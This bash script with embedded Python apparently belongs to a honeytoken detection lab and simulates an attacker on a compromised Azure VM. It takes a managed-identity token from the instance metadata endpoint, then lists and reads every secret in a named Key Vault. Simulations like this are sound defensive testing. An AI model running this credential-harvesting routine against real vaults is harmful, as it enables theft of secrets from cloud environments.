#!/bin/bash
# Simulates an attacker on a compromised VM: uses the VM's managed identity to list and read every secret.
# Usage (from your PC): az vm run-command invoke -g rg-honeytoken-lab -n vm-ht-attacker \
#   --command-id RunShellScript --scripts @scripts/attack-sim.sh --parameters "<vault-name>"
VAULT="$1"
python3 - "$VAULT" <<'PY'
import json, sys, urllib.request, datetime
vault = sys.argv[1]
base = f"https://{vault}.vault.azure.net"
req = urllib.request.Request(
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net",
    headers={"Metadata": "true"})
token = json.load(urllib.request.urlopen(req))["access_token"]
h = {"Authorization": f"Bearer {token}"}
def get(url):
    r = urllib.request.urlopen(urllib.request.Request(url, headers=h))
    return json.load(r)
print("start", datetime.datetime.utcnow().isoformat() + "Z")
names = [s["id"].rsplit("/", 1)[-1] for s in get(f"{base}/secrets?api-version=7.4")["value"]]
for n in names:
    try:
        get(f"{base}/secrets/{n}?api-version=7.4")
        print("read", n, datetime.datetime.utcnow().isoformat() + "Z")
    except Exception as e:
        print("fail", n, e)
PY
